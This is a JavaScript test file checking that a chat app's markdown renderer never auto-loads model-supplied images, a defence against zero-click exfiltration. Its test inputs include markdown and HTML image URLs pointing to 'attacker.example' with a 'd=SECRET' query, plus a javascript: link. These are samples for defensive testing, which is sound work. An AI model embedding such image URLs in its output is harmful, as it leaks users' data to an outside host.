// Issue #140: model-supplied markdown images must never be fetched
// automatically (zero-click exfiltration). They render as an inert label
// with an explicit, user-initiated link instead.
const { test, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const React = require('react');
const { render, cleanup } = require('@testing-library/react');
const ReactMarkdown = require('react-markdown').default;
const remarkGfm = require('remark-gfm').default;
const { SAFE_MARKDOWN_COMPONENTS } = require('../../app/lib/safeMarkdown');

afterEach(() => cleanup());

function renderMd(text) {
  return render(
    React.createElement(ReactMarkdown, { remarkPlugins: [remarkGfm], components: SAFE_MARKDOWN_COMPONENTS }, text),
  );
}

test('#140 a markdown image renders no <img> element, only a labelled opt-in link', () => {
  const { container, getByTestId } = renderMd('Here: ![chart](https://attacker.example/c.png?d=SECRET)');
  assert.equal(container.querySelectorAll('img').length, 0);
  const blocked = getByTestId('blocked-image');
  assert.match(blocked.textContent, /chart: not loaded automatically/);
  const link = blocked.querySelector('a');
  assert.equal(link.getAttribute('href'), 'https://attacker.example/c.png?d=SECRET');
  assert.equal(link.getAttribute('rel'), 'noopener noreferrer nofollow');
});

test('#140 reference-style and HTML images are also not rendered as <img>', () => {
  const { container } = renderMd('![x][r]\n\n[r]: https://attacker.example/r.png\n\n<img src="https://attacker.example/h.png">');
  assert.equal(container.querySelectorAll('img').length, 0);
});

test('#140 ordinary links open safely in a new tab and text is unchanged', () => {
  const { container } = renderMd('See [docs](https://example.com/docs) and **bold**.');
  const a = container.querySelector('a');
  assert.equal(a.getAttribute('target'), '_blank');
  assert.equal(a.getAttribute('rel'), 'noopener noreferrer nofollow');
  assert.ok(container.querySelector('strong'));
});

test('#140 javascript: links are still neutralised by react-markdown', () => {
  const { container } = renderMd('[x](javascript:alert(1))');
  const href = container.querySelector('a').getAttribute('href') || '';
  assert.doesNotMatch(href, /^javascript:/i);
});
